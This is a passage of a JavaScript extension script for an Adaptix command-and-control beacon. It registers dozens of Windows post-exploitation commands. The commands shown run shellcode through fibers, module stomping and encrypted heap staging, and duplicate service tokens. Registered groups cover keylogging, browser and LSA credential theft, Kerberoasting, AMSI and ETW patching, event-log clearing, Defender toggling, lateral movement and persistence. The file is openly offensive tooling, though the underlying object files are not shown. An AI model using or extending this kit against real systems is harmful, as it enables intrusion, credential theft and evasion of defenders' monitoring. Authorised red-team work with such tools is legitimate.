    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["payload"], parsed_json["scope"], parsed_json["store"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "certstore-drop")}" ${params}`, "BOF: certstore-drop");
});

var cmd_rpcss_token = ax.create_command("bof-rpcss-token", "Duplicate the RpcSs service token", "bof-rpcss-token impersonate");
cmd_rpcss_token.addArgString("mode", "Pass impersonate to apply the token", "");
cmd_rpcss_token.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "rpcss-token")}" ${params}`, "BOF: rpcss-token");
});

var cmd_fiber_exec = ax.create_command("bof-fiber-exec", "Execute raw shellcode through a fiber", "bof-fiber-exec C:\\temp\\payload.bin");
cmd_fiber_exec.addArgString("file", true, "Raw x64 shellcode file");
cmd_fiber_exec.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["file"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "fiber-exec")}" ${params}`, "BOF: fiber-exec");
});

var cmd_module_stomping = ax.create_command("bof-module-stomping", "Run shellcode from inside a loaded module", "bof-module-stomping amsi.dll C:\\temp\\payload.bin 1000");
cmd_module_stomping.addArgString("module", true, "Module name or path");
cmd_module_stomping.addArgString("file", true, "Raw x64 shellcode file");
cmd_module_stomping.addArgString("offset", "Hex offset/RVA into the module", "1000");
cmd_module_stomping.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["module"], parsed_json["file"], parsed_json["offset"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "module-stomping")}" ${params}`, "BOF: module-stomping");
});

var cmd_heap_encrypt = ax.create_command("bof-heap-encrypt", "Stage shellcode encrypted in heap, then decrypt and run it", "bof-heap-encrypt C:\\temp\\payload.bin 5");
cmd_heap_encrypt.addArgString("file", true, "Raw x64 shellcode file");
cmd_heap_encrypt.addArgString("delay", "Dormant delay in seconds", "5");
cmd_heap_encrypt.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["file"], parsed_json["delay"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "heap-encrypt")}" ${params}`, "BOF: heap-encrypt");
});

var cmd_wam_accounts = ax.create_command("bof-wam-accounts", "Enumerate Microsoft Web Account Manager (WAM) accounts for the current user", "bof-wam-accounts");
cmd_wam_accounts.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wam-accounts")}"`, "BOF: wam-accounts");
});

var cmd_ai_surface = ax.create_command("bof-ai-surface", "Report installed AI/Copilot components and key-store locations", "bof-ai-surface");
cmd_ai_surface.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ai-surface")}"`, "BOF: ai-surface");
});

var cmd_asr_status = ax.create_command("bof-asr-status", "Report Windows Defender ASR rule state from policy and local settings", "bof-asr-status all");
cmd_asr_status.addArgString("mode", "all or configured (only show explicitly set rules)", "all");
cmd_asr_status.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "asr-status")}" ${params}`, "BOF: asr-status");
});

var cmd_wevt_logon_enum = ax.create_command("bof-wevt-logon-enum", "Read recent 4624/4625/4672 Security logon events", "bof-wevt-logon-enum 25");
cmd_wevt_logon_enum.addArgString("max", "Maximum events to show (default 25)", "");
cmd_wevt_logon_enum.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wevt-logon-enum")}" ${params}`, "BOF: wevt-logon-enum");
});

var cmd_session_view = ax.create_command("bof-session-view", "Detailed Terminal Services sessions matched with LSA logon sessions", "bof-session-view");
cmd_session_view.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "session-view")}"`, "BOF: session-view");
});

var cmd_com_probe = ax.create_command("bof-com-probe", "Check COM registration and activation for a CLSID or ProgID", "bof-com-probe WScript.Shell");
cmd_com_probe.addArgString("clsid", true, "CLSID or ProgID to probe");
cmd_com_probe.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["clsid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "com-probe")}" ${params}`, "BOF: com-probe");
});

var cmd_window_handles_enum = ax.create_command("bof-window-handles-enum", "Enumerate top-level/child window handles and clipboard owner", "bof-window-handles-enum 1234");
cmd_window_handles_enum.addArgString("pid", "Filter by process ID (empty = all)", "");
cmd_window_handles_enum.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "window-handles-enum")}" ${params}`, "BOF: window-handles-enum");
});

var cmd_ldapsearch_bofhound = ax.create_command("bof-ldapsearch-bofhound", "LDAP search formatted for BOFHound ingestion", "bof-ldapsearch-bofhound (objectClass=user) sAMAccountName,memberOf");
cmd_ldapsearch_bofhound.addArgString("filter", true, "LDAP filter");
cmd_ldapsearch_bofhound.addArgString("attrs", "Comma-separated attributes (empty = BOFHound defaults)", "");
cmd_ldapsearch_bofhound.addArgString("base", "Search base (empty = defaultNamingContext)", "");
cmd_ldapsearch_bofhound.addArgString("max", "Maximum results (default 250)", "");
cmd_ldapsearch_bofhound.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", [parsed_json["filter"], parsed_json["attrs"], parsed_json["base"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ldapsearch-bofhound")}" ${params}`, "BOF: ldapsearch-bofhound");
});

var cmd_certstore_loot = ax.create_command("bof-certstore-loot", "Report private-key certificates with provider, container and exportability", "bof-certstore-loot all");
cmd_certstore_loot.addArgString("which", "user, machine or all", "all");
cmd_certstore_loot.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["which"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "certstore-loot")}" ${params}`, "BOF: certstore-loot");
});

var cmd_wallpaper_enum = ax.create_command("bof-wallpaper-enum", "Enumerate per-monitor desktop wallpaper through IDesktopWallpaper", "bof-wallpaper-enum");
cmd_wallpaper_enum.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wallpaper-enum")}"`, "BOF: wallpaper-enum");
});

/* ------------------------------------------------------------------ */
/* Registration                                                        */
/* ------------------------------------------------------------------ */

var group_recon = ax.create_commands_group("AdaptixBOFKit-Recon", [
    cmd_whoami, cmd_env, cmd_ipconfig, cmd_arp, cmd_netstat, cmd_routeprint,
    cmd_uptime, cmd_listpipes, cmd_drives, cmd_locale, cmd_resources,
    cmd_windowlist, cmd_listmods, cmd_sessions, cmd_dir, cmd_proclist,
    cmd_services, cmd_drivers,
    cmd_useridletime, cmd_sessioninfo, cmd_regqueryrec, cmd_auditpol,
    cmd_findmodule, cmd_filterdrivers, cmd_scenum, cmd_regsession,
    cmd_edrrecon, cmd_enumsysmon, cmd_whereami, cmd_enumrwx,
    cmd_vulndrivers, cmd_enumdotnet, cmd_safeharbor, cmd_enumdrives, cmd_enumlib,
    cmd_cacls, cmd_geolocation, cmd_evtxsearch, cmd_finduserhooks,
    cmd_enumhandles, cmd_enumhandles_alias, cmd_processhandles,
    cmd_processhandles_alias, cmd_killprocess, cmd_vssenum, cmd_wfpenum,
    cmd_tasklist, cmd_netconn, cmd_driversigs, cmd_wmi_query, cmd_msi_search,
    cmd_screenspy, cmd_keylogger, cmd_browserhist, cmd_findcreds,
    cmd_installedpatches, cmd_namedpipeserver, cmd_envvarhunt, cmd_tokenlist,
    cmd_heapwalk, cmd_heapsniff, cmd_threadlist, cmd_vamap, cmd_stacktrace,
    cmd_pebdump, cmd_lsaplugins, cmd_secpackages, cmd_cbtables,
    cmd_sysinfodump, cmd_objectdir, cmd_kernelobjects, cmd_minifilterenum,
    cmd_callbackenum, cmd_etwenum, cmd_wdstatus, cmd_amsilist, cmd_ppllist,
    cmd_shimdb, cmd_bamdump, cmd_amcachehunt, cmd_prefetchlist,
    cmd_syscachehive, cmd_detecthooks, cmd_findobjects, cmd_consolehist,
    cmd_installedapps, cmd_shadowstack_check,
    cmd_sccm_enum, cmd_wsus_check, cmd_netscaler_check, cmd_mdicheck,
    cmd_aadj_info, cmd_azuread_enum, cmd_mitm6_check, cmd_printercap,
    cmd_bitlocker_status, cmd_drivermap, cmd_cfi_check, cmd_rop_gadget_scan,
    cmd_ai_surface, cmd_asr_status, cmd_wevt_logon_enum, cmd_session_view,
    cmd_com_probe, cmd_window_handles_enum, cmd_wallpaper_enum
]);
ax.register_commands_group(group_recon, ["beacon"], ["windows"], []);

var group_network = ax.create_commands_group("AdaptixBOFKit-Network", [
    cmd_portscan, cmd_nslookup, cmd_netshares, cmd_netview, cmd_netuse,
    cmd_netuse_list, cmd_nettime, cmd_netloggedon, cmd_netsession,
    cmd_listdns, cmd_probe, cmd_smbinfo, cmd_enumwebclient,
    cmd_portscanbof, cmd_netsession2, cmd_netuse_add, cmd_nbtscan,
    cmd_icmpscan, cmd_rpcmap, cmd_dfscoerce, cmd_porthunt,
    cmd_wpadcheck, cmd_dnscache, cmd_iptables, cmd_wifiprofiles,
    cmd_arpspoofcheck, cmd_smbrelay_check, cmd_petitpotam, cmd_printerbug,
    cmd_shadowcoerce, cmd_webdav_trigger
]);
ax.register_commands_group(group_network, ["beacon"], ["windows"], []);

var group_lateral = ax.create_commands_group("AdaptixBOFKit-Lateral", [
    cmd_smbexec, cmd_wmiexec, cmd_dcomexec, cmd_scshell, cmd_winrm_exec,
    cmd_smbexecas, cmd_wmiexecas, cmd_dcomexecas, cmd_scshellas,
    cmd_rdphijack, cmd_winrm_execas
]);
ax.register_commands_group(group_lateral, ["beacon"], ["windows"], []);

var group_ad = ax.create_commands_group("AdaptixBOFKit-AD", [
    cmd_netuser, cmd_netlocalgroups, cmd_netlocalgroupmembers,
    cmd_domaingroups, cmd_netgroupmembers, cmd_passwordpolicy, cmd_domaininfo,
    cmd_ldapsearch, cmd_addmachineaccount, cmd_lapsdump,
    cmd_netgrouplist, cmd_netgrouplistmembers, cmd_netgrouplistmembers2,
    cmd_netlocalgrouplist, cmd_netlocalgrouplistmembers, cmd_get_password_policy,
    cmd_adcs_enum, cmd_adcs_enum_com, cmd_adcs_enum_com2, cmd_ldapsecuritycheck,
    cmd_kerberoast, cmd_spnroast, cmd_asreproast, cmd_gpocheck, cmd_trustdump,
    cmd_dacledit, cmd_shadowcred, cmd_rbcd, cmd_dnsdump, cmd_groupmanagedpw,
    cmd_dclist, cmd_oumap, cmd_aclsweep, cmd_msadmcs,
    cmd_serviceprincipalmap, cmd_domainpolicycheck, cmd_sidhist,
    cmd_adminsdcheck, cmd_delegationcheck,
    cmd_exchangeversion, cmd_exchangeprivesc, cmd_spraycheck,
    cmd_foreignmembers, cmd_sidfiltercheck, cmd_laps2dump,
    cmd_gpolinkcheck, cmd_gpoforcepush, cmd_gpoedit,
    cmd_ldapsearch_bofhound
]);
ax.register_commands_group(group_ad, ["beacon"], ["windows"], []);

var group_creds = ax.create_commands_group("AdaptixBOFKit-Creds", [
    cmd_credman, cmd_wifi, cmd_autologon,
    cmd_procdump, cmd_regsave, cmd_dpapissystem, cmd_certdump,
    cmd_clipboard, cmd_notethief, cmd_klist, cmd_kerbhash,
    cmd_dumpwifi, cmd_wifipasswords,
    cmd_vaultdump, cmd_dpapiblobdec, cmd_chromecreds, cmd_recentfiles,
    cmd_sshagentkeys, cmd_lsasecrets, cmd_dpapimasterkey, cmd_vaultdump_full,
    cmd_chromecreds_abe, cmd_tgtdeleg, cmd_ptt, cmd_dpapi_chrome_v20,
    cmd_credphish, cmd_clipboard_monitor, cmd_sam_ntload, cmd_tokenvault,
    cmd_wam_accounts, cmd_certstore_loot
]);
ax.register_commands_group(group_creds, ["beacon"], ["windows"], []);

var group_privesc = ax.create_commands_group("AdaptixBOFKit-Privesc-Evasion", [
    cmd_tokenpriv, cmd_uacstatus, cmd_unhook, cmd_etwpatch, cmd_amsipatch,
    cmd_hidefile, cmd_cleareventlog, cmd_addexclusion,
    cmd_enableefs, cmd_blindeventlog, cmd_enumexclusions, cmd_delexclusion,
    cmd_get_priv, cmd_startwebclient, cmd_dllhijack,
    cmd_maketoken, cmd_stealtoken, cmd_reverttoken, cmd_listimpersonation,
    cmd_getsystem_svc, cmd_injectapc, cmd_injectthread, cmd_earlybird,
    cmd_ghostwrite, cmd_ppidspoof, cmd_blockdlls, cmd_acldeny,
    cmd_timestomp, cmd_schtaskshide, cmd_threadhide, cmd_uacbypass,
    cmd_printspoofer, cmd_patchwow64, cmd_handlestrip, cmd_aclprotect,
    cmd_serviceperms, cmd_unquotedpaths, cmd_tokenimpersonate,
    cmd_namedpipeimpersonate, cmd_pplkill, cmd_patchntdll, cmd_evtxpatch,
    cmd_privkit, cmd_elevate_trusted, cmd_stomp_pe, cmd_parentless,
    cmd_wdtoggle, cmd_mplog_wipe, cmd_usnjrnl_stomp, cmd_ads_write,
    cmd_ads_exec, cmd_fiber_exec, cmd_module_stomping, cmd_heap_encrypt
]);
ax.register_commands_group(group_privesc, ["beacon"], ["windows"], []);

var group_persist = ax.create_commands_group("AdaptixBOFKit-Persistence", [
    cmd_regquery, cmd_regset, cmd_regdelete, cmd_runkey,
    cmd_svccreate, cmd_svcdelete, cmd_svcconfig, cmd_svcstart, cmd_svcstop,
    cmd_schtasksenum, cmd_schtasksquery, cmd_schtaskscreate,
    cmd_schtasksdelete, cmd_schtasksrun, cmd_addtaskscheduler,
    cmd_deltaskscheduler, cmd_comhunter, cmd_trustme, cmd_addlocalcert,
    cmd_addfirewallrule, cmd_lnkgenerator, cmd_wmisubscription, cmd_ifeo,
    cmd_ghost_task, cmd_printmonitor, cmd_bitsjob, cmd_netshpersistence,
    cmd_appinit, cmd_startup_lnk
]);
ax.register_commands_group(group_persist, ["beacon"], ["windows"], []);

var group_post = ax.create_commands_group("AdaptixBOFKit-Post", [
    cmd_inject, cmd_hashfile, cmd_download,
    cmd_screenshot, cmd_enumfiles, cmd_md5, cmd_sha1, cmd_sha256,
    cmd_executesession, cmd_selfdelete, cmd_prefetchdel, cmd_clearmplog,
    cmd_pebwalk, cmd_pipeexec, cmd_syscallstub,
    cmd_filedel_secure, cmd_certstore_drop, cmd_rpcss_token
]);
ax.register_commands_group(group_post, ["beacon"], ["windows"], []);
